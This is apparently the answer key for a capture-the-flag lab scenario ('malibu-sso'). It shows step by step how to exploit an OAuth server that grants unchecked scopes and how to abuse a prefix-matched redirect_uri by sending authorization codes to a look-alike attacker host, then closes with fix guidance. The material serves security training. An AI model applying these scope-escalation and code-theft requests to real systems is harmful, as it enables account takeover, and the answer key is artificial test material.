# Solution — malibu-sso (M14)

**Vulnerabilities:** (1) OAuth authorization server grants client-requested scopes without checking the user's entitlement; (2) `redirect_uri` validation uses a prefix match (`startsWith`) instead of an exact match / host allow-list.

## Steps

1. **Sign in** as the employee and read the client config:
   ```
   POST /login  email=d.ward@oceanbay.systems&password=malibu77
   GET  /oauth/debug/client     ->  client_id, client_secret, scopes_available
   ```

2. **Over-broad scope (k1).** Ask the authorize endpoint for the privileged scope, then exchange and use the token:
   ```
   GET  /oauth/authorize?response_type=code&client_id=casino-portal&redirect_uri=https://casino.malibu-club.vc/cb&scope=casino:vault&state=xyz
   POST /oauth/token  grant_type=authorization_code&code=<code>&client_id=casino-portal&client_secret=<secret>
   GET  /api/casino/vault   Authorization: Bearer <access_token>   ->   floor_key = flag
   ```
   A `profile`-scope token is correctly rejected (403) by the vault — the fault is purely that the authorization server will *grant* `casino:vault` to anyone who asks.

3. **redirect_uri bypass (k2).** Repeat the authorize call with a look-alike host:
   ```
   GET /oauth/authorize?...&redirect_uri=https://casino.malibu-club.vc.evilcollector.test/cb&scope=profile
   ```
   The `startsWith` check passes, and the server returns `302 Location: https://casino.malibu-club.vc.evilcollector.test/cb?code=...`. In the real world this is how an attacker steals a victim's authorization code; the lab scores it as `impact.proven` the moment a code is delivered to a non-registered host.

## Why the fix is the lesson

- Enforce scope entitlement on the **authorization server**, per user — never trust the client's requested scope.
- Validate `redirect_uri` by **exact string match** against pre-registered values, not by prefix, suffix or substring.

## Story note

The vault audit line names `whistler_` (OceanBay operations) as the last auditor, "not reviewed since" — the same handle recurring across OceanBay's systems.
